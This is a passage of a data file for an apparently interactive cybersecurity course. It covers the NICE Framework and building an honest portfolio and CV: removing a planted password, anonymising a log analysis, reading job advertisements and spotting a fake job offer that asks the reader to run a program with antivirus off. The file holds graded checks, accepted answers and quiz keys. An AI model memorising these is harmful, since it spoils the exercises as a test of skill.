017"],explHtml:"One real job can contain two or three work roles, and one role can be shared by several people."}],groups:[{title:"The common list",checks:["roles","pd","max","tks"]},{title:"Owen",checks:["look","practice","packet","rate"]},{title:"The plan",checks:["advice","weeks","plan"]}],walk:`<ol>
<li><code>jq &#39;.work_roles | length&#39; ~/nice/nice.json</code>: 42.</li>
<li><code>jq &#39;[.work_roles[] | select(.category == &quot;PD&quot;)] | length&#39; ~/nice/nice.json</code>: 7.</li>
<li>Defensive Cybersecurity, with 124.</li>
<li>Board: verbs are tasks, <em>of</em> is knowledge, <em>in</em> is skill.</li>
<li><code>cat ~/owen/signins/analysis.md ~/owen/letter.txt ~/owen/network.md</code></li>
<li>590 minutes of practice.</li>
<li>290 minutes of video about packet analysis.</li>
<li>Can show it: S0866, K0744. Done once: T1428, K0783. Heard or read: K0689, S0874. No trace: T1112, S0572.</li>
<li>Goal B. Draw, predict, run. Apply, and show the six.</li>
<li>Weeks 1 to 4: networks and Windows events. 5 to 8: own traffic, own rule. 9 to 12: write cases, practice day. Not now: exploits, 60 hours of video.</li>
<li><code>echo &#39;By 2026-12-20 I show Lily a sign-in in my own traffic, without notes (S0874).&#39; &gt; ~/owen/plan.md</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>The three kinds of statements in the NICE Framework</li>
<li>To search the framework with jq</li>
<li>To judge a person by evidence, also yourself</li>
<li>To write goals and a plan that you can really follow</li>
</ul>
<h2 id="s-three-kinds-of-statements">Three kinds of statements</h2>
<p>The NICE Framework describes work with thousands of small sentences. There are three kinds. The official short form is <strong>TKS</strong>:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Kind</th>
<th>Number</th>
<th>Begins with</th>
<th>How you get it</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Task</strong></td>
<td>T1112</td>
<td>a verb: <em>Validate network alerts</em></td>
<td>It is given to you</td>
</tr>
<tr>
<td><strong>Knowledge</strong></td>
<td>K0689</td>
<td><em>Knowledge of ...</em></td>
<td>Read, listen, ask</td>
</tr>
<tr>
<td><strong>Skill</strong></td>
<td>S0866</td>
<td><em>Skill in ...</em></td>
<td>Do it, often, with feedback</td>
</tr>
</tbody></table></div>
<p>A <strong>work role</strong> is a group of tasks with the knowledge and skills for them. Version 2.2.0 has 42 roles in 5 categories:</p>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Category</th>
<th>In short</th>
</tr>
</thead>
<tbody><tr>
<td>OG</td>
<td>Oversight and Governance</td>
<td>Lead, decide, check</td>
</tr>
<tr>
<td>DD</td>
<td>Design and Development</td>
<td>Plan and build</td>
</tr>
<tr>
<td>IO</td>
<td>Implementation and Operation</td>
<td>Run and look after</td>
</tr>
<tr>
<td>PD</td>
<td>Protection and Defense</td>
<td>Protect, notice, react</td>
</tr>
<tr>
<td>IN</td>
<td>Investigation</td>
<td>Crimes and evidence</td>
</tr>
</tbody></table></div>
<p>A shorter list of the roles lies in <code>~/nice/nice.json</code>. For each role it says how many tasks, knowledge statements and skills it has:</p>
<pre><code>jq &#39;.categories&#39; ~/nice/nice.json
jq &#39;.work_roles | length&#39; ~/nice/nice.json
jq &#39;[.work_roles[] | select(.category == &quot;IN&quot;)] | length&#39; ~/nice/nice.json
jq -r &#39;.work_roles[] | select(.category == &quot;PD&quot;) | &quot;\\(.knowledge) \\(.name)&quot;&#39; ~/nice/nice.json | sort -n
</code></pre>
<p>Do not be afraid of the numbers. Nobody fulfils 124 knowledge statements on the first day. They describe the whole field, not the entrance exam.</p>
<h2 id="s-four-steps-of-a-skill">Four steps of a skill</h2>
<p>&quot;I know Linux.&quot; What does it mean? Ask for the proof, and you find four steps:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Step</th>
<th>Example</th>
</tr>
</thead>
<tbody><tr>
<td><strong>No trace</strong></td>
<td>&quot;What is that?&quot;</td>
</tr>
<tr>
<td><strong>Heard or read</strong></td>
<td>Notes, videos, a chapter</td>
</tr>
<tr>
<td><strong>Done once</strong></td>
<td>It worked one time, perhaps with help</td>
</tr>
<tr>
<td><strong>Can show it</strong></td>
<td>Somebody else can see it, repeat it, and ask about it</td>
</tr>
</tbody></table></div>
<p>Be careful with videos. Watching somebody swim feels like learning, and you are still dry. A rule that helps many people: <strong>for every hour of watching, two hours of doing.</strong></p>
<p>A list of what you did, with minutes, is honest with you. <code>awk</code> adds up only the lines that fit:</p>
<pre><code>awk -F, &#39;$3 == &quot;practice&quot; {n += $4} END {print n}&#39; FILE
awk -F, &#39;$2 == &quot;linux&quot; &amp;&amp; $3 == &quot;practice&quot; {n += $4} END {print n}&#39; FILE
</code></pre>
<h2 id="s-from-reading-to-doing">From reading to doing</h2>
<p>How do you turn knowledge into a skill?</p>
<ol>
<li><strong>Predict, then look.</strong> Write down what a command will show. Run it. Where you were wrong, you learn.</li>
<li><strong>Explain it to somebody</strong> who does not know it. Where you begin to stutter, you have found the gap.</li>
<li><strong>Do it again without help</strong>, some days later.</li>
<li><strong>Write it down</strong>, so that a stranger could repeat it. That is your proof at the same time.</li>
</ol>
<p>Practise only on your own devices, in labs such as this one, or where you have written permission.</p>
<h2 id="s-goals-that-you-can-check">Goals that you can check</h2>
<p>&quot;Get better at networks&quot; is a wish. A goal has four parts:</p>
<blockquote>
<p>By <strong>20 December</strong> <em>(a day)</em> I <strong>record the traffic of my own server and explain a sign-in in it</strong> <em>(an action)</em>, <strong>without notes</strong> <em>(a limit)</em>, to <strong>Lily</strong> <em>(somebody who sees it)</em>.</p>
</blockquote>
<p>And a plan has an order: basics, use, show. What is exciting but not needed for the next step gets a place on the list <em>not now</em>. This is no loss. It is a decision.</p>
<h2 id="s-gaps-are-normal">Gaps are normal</h2>
<p>An advertisement is a wish list, not a law. If you fulfil a good half of it, apply. Show what you have, and say what you are doing about the rest. Never claim what you cannot do. The second question in the interview will find it, and in security, your word is what people pay for.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://csrc.nist.gov/pubs/sp/800/181/r1/final" target="_blank" rel="noopener noreferrer">NIST SP 800-181 Revision 1: the NICE Framework</a></li>
<li><a href="https://www.nist.gov/itl/applied-cybersecurity/nice/nice-framework-resource-center/nice-framework-current-versions" target="_blank" rel="noopener noreferrer">NIST: Current versions of the components, with downloads</a></li>
</ul>
`,module:"24-frameworks"},{schema_version:1,id:"13-portfolio-cv",title:"Portfolio, CV and the advertisement",summary:`Owen wants to apply. His best work contains the secrets of other people, his CV says "team player", and the advertisement asks for five years of experience in a beginner's job. Clean up, rewrite, and learn to read between the lines.`,track:"core",difficulty:"beginner",estimated_minutes:60,tags:["portfolio","cv","job advertisement","anonymise","secrets","application","scams"],objectives:["Decide what may go into a public portfolio","Find and remove secrets and names from your own work","Describe a project so that a stranger understands it","Write a CV with evidence instead of adjectives","Read an advertisement critically, and recognise a false one"],standards:{nist:["SP 800-181r1"],cwe:["CWE-312"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["risk","frames"],apps:["cvdesk","terminal","dossier","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"Can I put this online?",body:"Owen: Northgate Foods is looking for a junior analyst! I have put together a portfolio, it is in the folder portfolio. I would like to put it on the internet tonight. Would you have a look first?",icon:"cvdesk"},files:[{path:"/home/learner/portfolio/analysis.md",age:1,content:`# Failed sign-ins

I looked at the log of files01.harbourline.lab (10.20.4.17) for one week.

Most tries came from 203.0.113.9 and 198.51.100.140.
The account tyler.marsh@harbourline.lab was tried 412 times.
32 failures came from the office, 10.20.4.9. It was a printer.

Command: grep 'Failed password' auth.log | grep -oE 'from [0-9.]+' | sort | uniq -c | sort -rn
`},{path:"/home/learner/portfolio/count.sh",age:5,mode:"755",content:`#!/bin/bash
# failed sign-ins for each address
grep 'Failed password' "$1" | grep -oE 'from [0-9.]+' | sort | uniq -c | sort -rn
`},{path:"/home/learner/portfolio/notes/ideas.txt",age:8,content:`next: the same for Windows events
ask Paige whether the talk may go online
`},{path:"/home/learner/portfolio/notes/old-config.txt",age:30,content:`# copied from the backup server, to look at it at home
host = backup01.harbourline.lab
user = backup
password = Lantern-Berth-3
`},{path:"/home/learner/ads/README",age:0,content:`Six advertisements for beginners in security, collected by Owen in November.
The companies are invented.
`},{path:"/home/learner/ads/northgate.txt",age:2,content:`Junior Security Analyst, Northgate Foods
Linux and Windows basics, reading logs, clear writing. Python is a plus.
`},{path:"/home/learner/ads/bay-logistics.txt",age:4,content:`Security Operations, beginner, Bay Logistics
Shifts. You know networks and Linux. You write down what you do. English.
`},{path:"/home/learner/ads/tidal-cloud.txt",age:6,content:`Cyber Ninja, Tidal Cloud Services
Windows, networks, logs, shifts. You like to explain things in writing.
`},{path:"/home/learner/ads/harbour-authority.txt",age:9,content:`Assistant for information security, harbour authority
Rules, evidence, talking with departments. Very good writing. No programming.
`},{path:"/home/learner/ads/fern-bank.txt",age:11,content:`Trainee SOC, Fern Bank
Linux, networks, logs. Python or PowerShell. Writing reports. Check of your past.
`},{path:"/home/learner/ads/quay-software.txt",age:12,content:`Junior Application Security, Quay Software
You can program (Python or Java) and like to look at code of others. Writing.
`}],frames:{resume:{cv:{cv:!0}},cv:{name:"Owen Price",contact:"owen.price@mail.example, Harbour Town, portfolio: owen-price.example",lead:"Every line has three versions. Choose the one that a stranger can believe. The advertisement of Northgate wants: reading logs, Linux, clear writing.",file:"~/cv.txt",sections:[{title:"Profile",lines:[{id:"profile",label:"First sentence",options:[{id:"a",text:"Highly motivated, dynamic team player with a passion for cyber security.",why:"It fits everybody, so it says nothing. What have you done?"},{id:"b",text:"Planner at a shipping company, moving into security operations. I analyse logs on Linux, and I write down what I find.",good:!0,why:"Who, where to, and what he can do. In two sentences."},{id:"c",text:"Cyber security expert and ethical hacker.",why:"Expert in what? The first question in the interview will hurt."}]},{id:"personal",label:"About the person",options:[{id:"a",text:"Born 4 May 1999, single, no children, 1.82 m.",why:"In the UK and the US this does not belong in a CV. It has nothing to do with the work, and a stranger can misuse it."},{id:"b",text:"National insurance number and home address on request.",why:"Nobody needs that for an application. Give such numbers only to an employer who has hired you."},{id:"c",text:"Harbour Town, ready for shift work, from February.",good:!0,why:"Exactly what the other side needs to plan."}]}]},{title:"Projects",lines:[{id:"logs",label:"Analysis of sign-ins",options:[{id:"a",text:"Analysed 4,212 lines of a sign-in log with grep and awk. Found two addresses with 98 per cent of the failed tries. Script and report are in my portfolio.",good:!0,why:"What, with what, result, proof. One can ask about every word of it."},{id:"b",text:"Very good knowledge of log analysis (9/10).",why:"Nine of ten of what? Nobody can check that."},{id:"c",text:"Hacked and analysed servers.",why:"It sounds like something that he had no permission for."}]},{id:"server",label:"Own server",options:[{id:"a",text:"Linux, Debian, SSH, bash, cron, firewall, backup, Docker, Kubernetes, cloud",why:"A list of words. And three of them he has never used."},{id:"b",text:"Run a Debian server at home since August: sign-in only with a key, automatic updates, weekly backup. Restore tested on 4 October.",good:!0,why:"The restore test is the word at which a professional looks up."},{id:"c",text:"Interested in Linux.",why:"Too modest. He runs a server and has repaired it twice."}]}]},{title:"Work",lines:[{id:"job",label:"Harbourline, planning",options:[{id:"a",text:"Responsible for various tasks in the area of planning.",why:"Which ones? And what came out of it?"},{id:"b",text:"Plan 40 departures a week, together with four departments. When the mail service failed in September, I informed IT and wrote down the times.",good:!0,why:"Another job, but it shows what a shift needs: overview, calm, writing."},{id:"c",text:"Found a serious security incident at Harbourline: on 18 November, attackers stole customer data.",why:"He is telling the secrets of his employer. The next employer thinks: soon he will do that with ours."}]},{id:"talk",label:"Talk for the office",options:[{id:"a",text:"Gave a talk about false mails for eleven colleagues. Two of them reported a real one in the week after.",good:!0,why:"An action and an effect. This is the clear explaining that the advertisement wants."},{id:"b",text:"Excellent presentation skills.",why:"Says who?"},{id:"c",text:"Trained the whole company in security.",why:"Eleven people, 20 minutes, with help. One question, and the sentence is gone."}]}]},{title:"Learning",lines:[{id:"learn",label:"What is still missing",options:[{id:"a",text:"Learning now: network traffic. By 20 December I explain a recorded sign-in without notes.",good:!0,why:"Open about a gap, and with a plan. This is rare, and it is remembered."},{id:"b",text:"Expert knowledge in packet analysis.",why:"290 minutes of video. The first question will show it."},{id:"c",text:"Unfortunately I do not know anything about networks yet.",why:"Honest, but he makes himself smaller than he is, and does not say what he does about it."}]}]}],advert:{firm:"Northgate Foods, Security Operations",title:"Junior Security Analyst",intro:"We are looking for somebody for our early and late shifts, from February.",lead:"Read every line and decide what it really says. Not everything that stands there is a condition.",kinds:[["must","Condition"],["nice","Wish"],["work","The work itself"],["warn","Ask about it"],["empty","Says nothing"]],lines:[{id:"log",t:"You can read log files on Linux and Windows and say what is unusual.",want:"must",yes:"The heart of the job. Show an example.",no:"Could somebody do the job without it?"},{id:"write",t:"You write so clearly that the next shift understands you.",want:"must",yes:"Your application is the first sample of it.",no:"Think of the handover at the end of the shift. Is it possible without?"},{id:"py",t:"Python would be a plus.",want:"nice",yes:'"Would be a plus" means: tell us if you have it.',no:"Read the last three words."},{id:"cloud",t:"Ideally you have seen a cloud environment before.",want:"nice",yes:'"Ideally" is a wish.',no:"What does the first word say?"},{id:"alarm",t:"You sort alarms, write down cases and hand over to the next shift.",want:"work",yes:"This tells you how the day looks.",no:"It does not say what you must have. It says what you will do."},{id:"shift",t:"We work in early and late shifts, also on weekends.",want:["work","must"],yes:"Ask yourself honestly whether you want that.",no:"This describes the working life."},{id:"five",t:"At least five years of experience in the same position.",want:"warn",yes:"Junior and five years do not fit together. Perhaps a copied text. Ask, or apply all the same.",no:"Look at the title of the job once more."},{id:"flex",t:"We expect you to be reachable at any time.",want:"warn",yes:"Ask: how often, and how is it paid?",no:"What does that mean on a Sunday at three in the morning?"},{id:"fam",t:"We are a young, dynamic family with flat hierarchies.",want:"empty",yes:"Pretty, and without content.",no:"What do you know now that you did not know before?"},{id:"rock",t:"You are a rock star with a hacker mindset.",want:"empty",yes:"Nobody can check it, so nobody needs to fulfil it.",no:"Is there anything in it that one can do, or have?"}]}}},risk:{dossier:{title:"May I, and is it real?",judge:"Your answer",empty:"Choose an entry.",items:[{id:"own",name:"Idea 1: my practice server",sub:"Analysis of sign-ins",tabs:[{t:"The idea",body:'The analysis of failed sign-ins. The server belongs to the harbour school, which wrote: "You may publish your work, if no names and addresses of us are in it."'}],ask:[{id:"d",label:"Into the portfolio?",options:["Yes, after cleaning","No, never","Only with written permission of the owner"],want:["Yes, after cleaning"],yes:"The permission is there, with one condition. Now fulfil it.",no:"Read what the school has written."}]},{id:"work",name:"Idea 2: the case at work",sub:"The night on WS-12",tabs:[{t:"The idea",body:'"I could describe the real attack on Harbourline. That would impress everybody! I have the logs at home."'}],ask:[{id:"d",label:"Into the portfolio?",options:["Yes, after cleaning","No, never","Only with written permission of the owner"],want:["Only with written permission of the owner"],yes:"It is not his story, but that of the company. Without a yes from Mary: no. And the logs do not belong at home.",no:"To whom do this story and these logs belong?"}]},{id:"wifi",name:"Idea 3: the neighbour",sub:"His Wi-Fi",tabs:[{t:"The idea",body:`"The password of my neighbour's Wi-Fi was easy to guess. I could show how I did it, without his name."`}],ask:[{id:"d",label:"Into the portfolio?",options:["Yes, after cleaning","No, never","Only with written permission of the owner"],want:["No, never"],yes:"He had no permission. That is a crime, and he would put the proof of it on the internet himself.",no:"Did the neighbour allow it? And does leaving out his name change that?"}]},{id:"scam",name:"The other offer",sub:"Remote Security Consultant, start at once",tabs:[{t:"The message",body:`"Dear candidate,

your profile has convinced us **without an interview**. You will earn a lot from home.

Please send us a photo of your passport today and pay 180 pounds for your equipment. For the test, start the attached program \`skills-test.exe\` on your own computer. You must switch off your antivirus for it.

HR Department, careers-northgate-foods.example"`}],ask:[{id:"d",label:"What is this?",options:["A lucky chance","A normal offer with a small fee","A fraud. Report it to the real Northgate, and do not open anything"],want:["A fraud. Report it to the real Northgate, and do not open anything"],yes:"No interview, a passport, money, a program, a false domain. False job offers are a well-known way to spread malware, and people in security get them too.",no:"Who pays whom, when you get a job? And why should the antivirus be off?"}]}]}}},checks:[{id:"may",title:"What may go into a public portfolio? Decide about Owen's three ideas in **May I, and is it real?**",type:"simulated_state",condition:"case.own == ok && case.work == ok && case.wifi == ok",see:{t:"May I publish that?",id:"s-may-i-publish-that"},near:[{k:"if",cond:"case.wifi == open",html:"Did the neighbour agree? Without permission it is a crime, with or without his name."},{k:"if",cond:"case.solved >= 2",html:"Nearly. To whom does the story of a company belong?"}],hints:["Open <code>May I, and is it real?</code>, the entries that begin with Idea.","One owner has already said yes, with a condition. One owner was never asked. And one person has never allowed it.","Practice server: yes, after cleaning. Case at work: only with written permission. Neighbour: no, never."],learnHtml:"Owen has three ideas for his portfolio. All three are technically interesting. But for one of them he could lose his job, and for another one he could go to court. Ask the same three questions each time: was I allowed, to whom does it belong, and what is in it?",answer:{steps:["Practice server: yes, after cleaning.","Case at work: only with written permission.","Neighbour: no, never."]},titleHtml:"What may go into a public portfolio? Decide about Owen&#39;s three ideas in <strong>May I, and is it real?</strong>"},{id:"secret",title:"Before anything goes online: search the whole folder `~/portfolio` for passwords. In which file is one?",type:"answer_submitted",prompt:"File name",accept:["old-config.txt","notes/old-config.txt","~/portfolio/notes/old-config.txt","/home/learner/portfolio/notes/old-config.txt"],see:{t:"Finding secrets",id:"s-finding-secrets"},near:[{k:"ans",v:"analysis.md",html:"There stands &quot;Failed password&quot;, a text from the log. Which file has a password in it?"},{k:"ans",v:"count.sh",html:"This is the search command. Which file has a password in it?"},{k:"prog",name:"grep"}],hints:["<code>grep</code> with <code>-r</code> goes through all folders.","<code>grep -ri passw ~/portfolio</code> finds password, Password and passwd.","The scripts speak about failed passwords, that is harmless. But <strong>old-config.txt</strong> in the folder notes contains a real one."],learnHtml:"One idea remains. Before it goes online, search. Do not rely on your memory: Owen has put a file into this folder weeks ago, and forgotten it. Search all subfolders at once.",answer:{v:"old-config.txt"},titleHtml:"Before anything goes online: search the whole folder <code>~/portfolio</code> for passwords. In which file is one?"},{id:"gone",title:"This file has no place here. Remove it from the portfolio",type:"simulated_state",condition:"gone(/home/learner/portfolio/notes/old-config.txt) && exists(/home/learner/portfolio/analysis.md)",see:{t:"Finding secrets",id:"s-finding-secrets"},near:[{k:"if",cond:"gone(/home/learner/portfolio/analysis.md)",html:"The analysis is gone as well. Press Reset at the top to begin again."},{k:"prog",name:"rm"}],hints:["Remove only this one file.","The command is <code>rm</code>.","<code>rm ~/portfolio/notes/old-config.txt</code>"],learnHtml:"A file with the password of the backup server, copied home &quot;to look at it&quot;. It has no place in a portfolio. And because it was on a private computer, somebody at work must hear about it as well, and the password must be changed.",answer:{cmds:["rm ~/portfolio/notes/old-config.txt"]},titleHtml:"This file has no place here. Remove it from the portfolio"},{id:"lines",title:"How many lines of `analysis.md` contain the name of the company, *harbourline*?",type:"answer_submitted",prompt:"Number",accept:["2","two"],see:{t:"Finding secrets",id:"s-finding-secrets"},near:[{k:"ans",v:"3",html:"There are three things to hide, but the word stands in two lines."},{k:"prog",name:"grep"}],hints:["<code>grep -c</code> counts lines. <code>-i</code> ignores big and small letters.","<code>grep -ci harbourline ~/portfolio/analysis.md</code>","There are <strong>2</strong>: the name of the server, and a mail address."],learnHtml:"Now the analysis itself. It is good work, but a stranger learns more from it than he should. First count: in how many lines does the name of the company stand?",answer:{v:"2"},titleHtml:"How many lines of <code>analysis.md</code> contain the name of the company, <em>harbourline</em>?"},{id:"clean",title:"Clean `analysis.md`: no name of the company, no name of a person, no internal address (`10.20.4.`)",type:"simulated_state",condition:"exists(/home/learner/portfolio/analysis.md) && !has(/home/learner/portfolio/analysis.md, /harbourline|tyler|marsh|10\\.20\\.4\\./i) && has(/home/learner/portfolio/analysis.md, /Failed password/) && has(/home/learner/portfolio/analysis.md, /412/)",see:{t:"Finding secrets",id:"s-finding-secrets"},near:[{k:"if",cond:"exists(/home/learner/portfolio/analysis.md) && has(/home/learner/portfolio/analysis.md, /10\\.20\\.4\\./)",html:"There is still an internal address in it."},{k:"if",cond:"exists(/home/learner/portfolio/analysis.md) && has(/home/learner/portfolio/analysis.md, /tyler/i)",html:"Tyler has not agreed to stand on the internet."},{k:"if",cond:"exists(/home/learner/portfolio/analysis.md) && !has(/home/learner/portfolio/analysis.md, /412/)",html:"You have deleted too much. The numbers should stay. Press Reset to begin again."},{k:"prog",name:"sed"},{k:"prog",name:"nano"}],hints:["Three things: <code>files01.harbourline.lab</code>, <code>tyler.marsh@harbourline.lab</code>, and addresses that begin with <code>10.20.4.</code>","<code>sed -i &#39;s/old/new/g&#39;</code> replaces in the file itself. Write a point as <code>\\.</code>","<code>sed -i &#39;s/files01\\.harbourline\\.lab/server1/g; s/tyler\\.marsh@[a-z.]*/user1/g; s/10\\.20\\.4\\./192.0.2./g&#39; ~/portfolio/analysis.md</code>"],learnHtml:"Replace the names, do not delete the lines. The text must still make sense afterwards: a server, an account, an address of the office. The addresses of the attackers may stay, and so may all numbers.",answer:{cmds:["sed -i 's/files01\\.harbourline\\.lab/server1/g; s/tyler\\.marsh@[a-z.]*/user1/g; s/10\\.20\\.4\\./192.0.2./g' ~/portfolio/analysis.md"]},titleHtml:"Clean <code>analysis.md</code>: no name of the company, no name of a person, no internal address (<code>10.20.4.</code>)"},{id:"readme",title:"Write a `README.md` for the portfolio with four headings: `## Question`, `## Method`, `## Result`, `## Limits`",type:"simulated_state",condition:"has(/home/learner/portfolio/README.md, /^#+\\s*Question/mi) && has(/home/learner/portfolio/README.md, /^#+\\s*Method/mi) && has(/home/learner/portfolio/README.md, /^#+\\s*Result/mi) && has(/home/learner/portfolio/README.md, /^#+\\s*Limits/mi)",see:{t:"Show your work",id:"s-show-your-work"},near:[{k:"if",cond:"exists(/home/learner/portfolio/README.md) && !has(/home/learner/portfolio/README.md, /Limits/i)",html:"The honest heading is missing: Limits."},{k:"if",cond:"exists(/home/learner/portfolio/README.md)",html:"All four headings must be there, each at the beginning of a line with <code>##</code>."},{k:"prog",name:"printf"},{k:"prog",name:"nano"}],hints:["Make the file <code>~/portfolio/README.md</code> with an editor, or with <code>printf</code> in one line.","Headings in Markdown begin with <code>##</code>: Question, Method, Result, Limits.","<code>printf &#39;## Question\\nDoes somebody guess passwords?\\n\\n## Method\\ngrep and awk, see count.sh\\n\\n## Result\\nTwo addresses caused 98 per cent.\\n\\n## Limits\\nOnly one week, only one server.\\n&#39; &gt; ~/portfolio/README.md</code>"],learnHtml:"Somebody finds the page of Owen and has one minute. What does he need, to understand and to believe it? Four headings, with one or two sentences below each. The last one is the most honest and the most convincing.",answer:{cmds:["printf '## Question\\nDoes somebody guess passwords?\\n\\n## Method\\ngrep and awk, see count.sh\\n\\n## Result\\nTwo addresses caused 98 per cent.\\n\\n## Limits\\nOnly one week, only one server.\\n' > ~/portfolio/README.md"]},titleHtml:"Write a <code>README.md</code> for the portfolio with four headings: <code>## Question</code>, <code>## Method</code>, <code>## Result</code>, <code>## Limits</code>"},{id:"market",title:"Owen has collected six advertisements. In how many of them does *Linux* stand?",detail:"`~/ads`",type:"answer_submitted",prompt:"Number",accept:["3","three"],see:{t:"Reading an advertisement",id:"s-reading-an-advertisement"},near:[{k:"ans",v:"6",html:"Not all of them. Let grep count."},{k:"prog",name:"grep"}],hints:["<code>grep -il</code> shows the files that contain a word.","<code>grep -il linux ~/ads/*.txt</code>","Linux stands in <strong>3</strong> of the six."],learnHtml:"Owen looks at one advertisement and worries about every line. It is better to read several, and to look for what they have in common. He has collected six. Count, as you have done with logs.",answer:{v:"3"},titleHtml:"Owen has collected six advertisements. In how many of them does <em>Linux</em> stand?",detailHtml:"<code>~/ads</code>"},{id:"all",title:"And which one ability is wanted in all six of them, in different words?",type:"answer_submitted",prompt:"One word",accept:["writing","write","to write","written","clear writing","writing clearly"],see:{t:"Reading an advertisement",id:"s-reading-an-advertisement"},near:[{k:"ans",v:"linux",html:"Only in three of them."},{k:"ans",v:"english",html:"Only in one of them."},{k:"ans",v:"logs",html:"Not in all of them. The harbour authority does not mention logs."},{k:"prog",name:"cat"}],hints:["<code>cat ~/ads/*.txt</code>","&quot;clear writing&quot;, &quot;you write down what you do&quot;, &quot;to explain things in writing&quot; ...","It is <strong>writing</strong>. And it is the ability that beginners train the least."],learnHtml:"Linux in three, Python in three, shifts in two. But there is one ability that all six want. Each of them says it a little differently, so a simple search is not enough. Read them.",answer:{v:"writing"},titleHtml:"And which one ability is wanted in all six of them, in different words?"},{id:"ad",title:"Read the advertisement of Northgate line by line, in the **CV Desk**. What does each line really say?",type:"simulated_state",condition:"ad == ok",see:{t:"Reading an advertisement",id:"s-reading-an-advertisement"},near:[{k:"if",cond:"ad.n >= 8",html:"Nearly. Look for the red lines."},{k:"if",cond:"ad.five == must",html:"Five years of experience for a junior position? Look at the title."}],hints:["<code>CV Desk</code>, first tab. &quot;A plus&quot; and &quot;ideally&quot; are wishes.","What does not fit to the word Junior in the title? And which lines could stand in every advertisement of the world?","Condition: logs, writing. Wish: Python, cloud. The work itself: alarms, shifts. Ask about it: five years, reachable at any time. Says nothing: family, rock star."],learnHtml:"Now the one that matters. Ten lines, and only a few of them are real conditions. Sort them. When you do not know, ask: could somebody do this job without it?",answer:{steps:["Condition: logs, writing.","Wish: Python, cloud.","The work itself: alarms, shifts.","Ask about it: five years, reachable at any time.","Says nothing: family, rock star."]},titleHtml:"Read the advertisement of Northgate line by line, in the <strong>CV Desk</strong>. What does each line really say?"},{id:"cv",title:"Now his CV: choose the version of each line that a stranger can believe",type:"simulated_state",condition:"cv == ok",see:{t:"A CV that can be believed",id:"s-a-cv-that-can-be-believed"},near:[{k:"if",cond:"cv.job == c",html:"He is telling a secret of Harbourline. What will the next employer think?"},{k:"if",cond:"cv.n >= 5",html:"Nearly. Read the red lines: who could check them?"}],hints:["Look for sentences with an action, a result and a place where one can see it.","Too modest is wrong too. And nobody should tell secrets of his employer.","Planner ... moving into security. Harbour Town, ready for shift work. Analysed 4,212 lines. Run a Debian server. Plan 40 departures. Gave a talk. Learning now."],learnHtml:"Every line has three versions: one boasts, one says nothing or too much, and one can be proved. Imagine you do not know Owen, and you have twenty of these on your desk. Which version makes you curious, and stands up to a question?",answer:{steps:["Planner ... moving into security.","Harbour Town, ready for shift work.","Analysed 4,212 lines.","Run a Debian server.","Plan 40 departures.","Gave a talk.","Learning now."]},titleHtml:"Now his CV: choose the version of each line that a stranger can believe"},{id:"view",title:"Look at the finished CV as others see it",type:"simulated_state",condition:"cv == ok && cv.view == read",see:{t:"A CV that can be believed",id:"s-a-cv-that-can-be-believed"},near:[{k:"if",cond:"cv != ok",html:"First finish all lines in the tab <code>My CV</code>."}],hints:["The CV Desk has a third tab.","<code>As others see it</code>"],learnHtml:"You have seen the lines one by one. Now look at the whole thing, as somebody sees it who does not know him. Half a minute: do you know who he is, what he can do, and when he can begin?",answer:{steps:["<code>As others see it</code>"]},titleHtml:"Look at the finished CV as others see it"},{id:"scam",title:"Owen has got another offer, and it sounds wonderful. What is it?",type:"simulated_state",condition:"case.scam == ok",see:{t:"False offers",id:"s-false-offers"},near:[{k:"if",cond:"case.scam == open",html:"Who pays whom, when somebody gets a job?"}],hints:["Open the last entry in <code>May I, and is it real?</code>","He shall pay, send his passport, and switch off his antivirus. And look at the domain.","A fraud. Report it to the real Northgate, and do not open anything."],learnHtml:"In the evening, Owen is very happy: another offer, without any interview, well paid, from home. He only has to do three small things tonight. Look at it before he does them.",answer:{steps:["A fraud.","Report it to the real Northgate, and do not open anything."]},titleHtml:"Owen has got another offer, and it sounds wonderful. What is it?"}],flags:[],quiz:[{id:"q1",prompt:"You had a great case at work. May it go into your portfolio?",options:["Yes, it was my work","Only if the employer agrees in writing","Yes, but only on weekends","Yes, if I leave out the name of the company, everybody does it like that"],correct:1,explanation:"The case belongs to the employer and his customers. And often one recognises the company without a name.",promptHtml:"You had a great case at work. May it go into your portfolio?",optionsHtml:["Yes, it was my work","Only if the employer agrees in writing","Yes, but only on weekends","Yes, if I leave out the name of the company, everybody does it like that"],explHtml:"The case belongs to the employer and his customers. And often one recognises the company without a name."},{id:"q2",prompt:"Which sentence is the strongest one in a CV?",options:["Analysed a week of logs, found two attackers, script online","Passionate about logs since childhood, and always ready to learn more","Excellent analytical skills and a high degree of motivation","Log analysis: 9 of 10 points"],correct:0,explanation:"What, result, proof. Adjectives and points cannot be checked.",promptHtml:"Which sentence is the strongest one in a CV?",optionsHtml:["Analysed a week of logs, found two attackers, script online","Passionate about logs since childhood, and always ready to learn more","Excellent analytical skills and a high degree of motivation","Log analysis: 9 of 10 points"],explHtml:"What, result, proof. Adjectives and points cannot be checked."},{id:"q3",prompt:'"Python would be a plus", says the advertisement, and you do not know it. What does this mean for you?',options:["You must not apply","You should write that you know it","You can apply, it is a wish and no condition","The advertisement is false"],correct:2,explanation:"Must and can are different things. Mention what you have, and what you are learning.",promptHtml:"&quot;Python would be a plus&quot;, says the advertisement, and you do not know it. What does this mean for you?",optionsHtml:["You must not apply","You should write that you know it","You can apply, it is a wish and no condition","The advertisement is false"],explHtml:"Must and can are different things. Mention what you have, and what you are learning."},{id:"q4",prompt:"You have put a password online by mistake and delete the file an hour later. Is it over?",options:["No, you must delete your whole account","Yes, if nobody has written to you until the evening","Yes, it is deleted","No, the password must be changed, because somebody may have copied it"],correct:3,explanation:"Programs search public pages for secrets within minutes. And in a Git repository, the old version is still in the history.",promptHtml:"You have put a password online by mistake and delete the file an hour later. Is it over?",optionsHtml:["No, you must delete your whole account","Yes, if nobody has written to you until the evening","Yes, it is deleted","No, the password must be changed, because somebody may have copied it"],explHtml:"Programs search public pages for secrets within minutes. And in a Git repository, the old version is still in the history."},{id:"q5",prompt:"Which sign shows most clearly that a job offer is a fraud?",options:["The first interview is by video, and somebody from the team is there too","You shall pay something first","The job is in another city","The company is 